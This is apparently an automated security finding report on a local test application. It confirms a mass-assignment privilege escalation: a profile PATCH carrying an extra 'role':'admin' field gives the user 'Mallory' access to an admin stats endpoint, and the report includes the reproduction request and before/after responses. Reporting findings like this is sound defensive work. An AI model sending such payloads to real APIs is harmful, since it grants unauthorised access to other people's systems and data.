Security finding owasp-005-finding (full report)
Title: Mass Assignment -> Privilege Escalation
Vulnerability class: other
Target: http://127.0.0.1:4005
Endpoint / component: PATCH /api/profile ; GET /api/admin/stats
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: PATCH http://127.0.0.1:4005/api/profile with header "Authorization: Bearer tok_mallory" and JSON body {"display_name": "Mallory", "role": "admin"}, then GET http://127.0.0.1:4005/api/admin/stats with the same token
  Observed side effect: PRIV-ESC CONFIRMED: member self-promoted to admin via mass assignment.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Before: Mallory hits the admin endpoint (should be denied):
    {"error":"admins only"} [HTTP 403]
    -- Attack: PATCH profile with an extra role field:
    {"message":"profile updated","user":{"id":1,"email":"mallory@acme.test","role":"admin","display_name":"Mallory"}}
    -- After: Mallory hits the admin endpoint again:
       {"secret":"ADMIN DASHBOARD: 1,284 tenants, $9.3M MRR"} [HTTP 200]
    >>> PRIV-ESC CONFIRMED: member self-promoted to admin via mass assignment.
